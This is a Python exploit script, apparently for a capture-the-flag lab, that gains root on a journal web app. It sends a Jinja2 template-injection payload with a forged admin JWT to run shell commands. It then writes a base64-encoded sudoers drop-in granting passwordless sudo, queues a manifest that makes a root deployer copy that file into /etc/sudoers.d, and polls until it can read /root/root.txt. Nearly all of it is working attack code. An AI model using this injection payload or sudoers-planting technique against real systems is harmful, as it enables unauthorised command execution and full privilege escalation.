#!/usr/bin/env python3
"""Argentina flag-2 chain: SSTI RCE (as inkdrop) -> abuse root ink-deployer
`copy` action to install a sudoers drop-in -> sudo read /root/root.txt."""
import json, time, importlib.util, base64, sys
spec = importlib.util.spec_from_file_location("mfetch", "mfetch.py")
mf = importlib.util.module_from_spec(spec); spec.loader.exec_module(mf)

H = "app.journal.secdojo"
FORGED = open("forged_admin.jwt").read().strip()

def ssti(cmd):
    body = json.dumps({"template": "{{ cycler.__init__.__globals__.os.popen(c).read() }}",
                       "context": {"c": cmd}})
    head, b = mf.http("POST", "/admin/template/preview", H,
                      {"Authorization": "Bearer " + FORGED, "Content-Type": "application/json"}, body)
    try:
        return json.loads(b).get("rendered", b.decode("latin1"))
    except Exception:
        return b.decode("latin1")

sudoers = b"inkdrop ALL=(ALL) NOPASSWD: ALL\n"
manifest = b"""name: "pwn-deploy"
version: "1.0.0"
date: "2026-12-10"
author: "ops"
actions:
  - type: copy
    src: /opt/inkdrop/deploy/sudoers_pwn
    dest: /etc/sudoers.d/zzz_pwn
"""

b_sudo = base64.b64encode(sudoers).decode()
b_man = base64.b64encode(manifest).decode()

print("[*] staging sudoers payload + manifest via SSTI RCE (as inkdrop)")
print(ssti(f"echo {b_sudo} | base64 -d > /opt/inkdrop/deploy/sudoers_pwn && echo WROTE_SUDOERS"))
# drop manifest LAST into queue so the deployer sees a complete payload
print(ssti(f"echo {b_man} | base64 -d > /opt/inkdrop/deploy/queue/pwn.yaml && echo WROTE_MANIFEST"))
print("[*] queue now:")
print(ssti("ls -la /opt/inkdrop/deploy/queue /etc/sudoers.d 2>&1"))

print("[*] waiting for root ink-deployer (runs every 60s) ...")
flag = None
for i in range(14):  # ~140s
    time.sleep(10)
    out = ssti("sudo -n cat /root/root.txt 2>&1")
    print(f"  t+{(i+1)*10}s: {out.strip()[:120]}")
    if "flag_" in out:
        flag = out.strip(); break
    # check if manifest was archived (deployer ran)
    if i in (6, 10):
        print("   archive:", ssti("ls /opt/inkdrop/deploy/archive 2>&1").strip())

print("\n===== RESULT =====")
if flag:
    print("ROOT FLAG:", flag)
    print(ssti("sudo -n id; sudo -n cat /root/root.txt"))
else:
    print("not yet; diagnostics:")
    print(ssti("ls -la /etc/sudoers.d/ 2>&1; echo ==; sudo -n -l 2>&1; echo ==; tail -5 /var/log/ink-deployer.log 2>&1; echo ==ARCHIVE; ls -la /opt/inkdrop/deploy/archive 2>&1; echo ==QUEUE; ls -la /opt/inkdrop/deploy/queue 2>&1"))
